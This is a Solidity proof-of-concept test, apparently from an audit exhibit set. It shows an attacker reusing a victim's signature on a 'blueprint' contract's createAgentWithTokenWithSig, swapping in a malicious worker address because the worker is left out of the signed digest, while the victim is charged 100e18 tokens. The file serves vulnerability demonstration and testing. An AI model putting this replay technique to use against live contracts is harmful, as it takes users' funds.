// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_447_L08b1b2_r3 is ExhibitHarness {
    address constant MALICIOUS_WORKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("fund_loss", 100e18);
        _impact("fund_loss_amount", 100e18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(blueprint.feeCollectionWalletAddress());

        // admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server";

        // victim signs a legitimate deployment request (worker not in digest)
        (bytes memory sig, address victim) = generateSignature(pid, proposal, serverURL);
        _victim(victim);

        // victim funds and approves protocol for normal fee payment
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        uint256 balBefore = mockToken.balanceOf(victim);

        // attacker replays victim's signature but substitutes malicious worker
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, MALICIOUS_WORKER, serverURL, address(mockToken), sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 100e18, "victim did not pay");
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, MALICIOUS_WORKER, "malicious worker not assigned");
    }
}
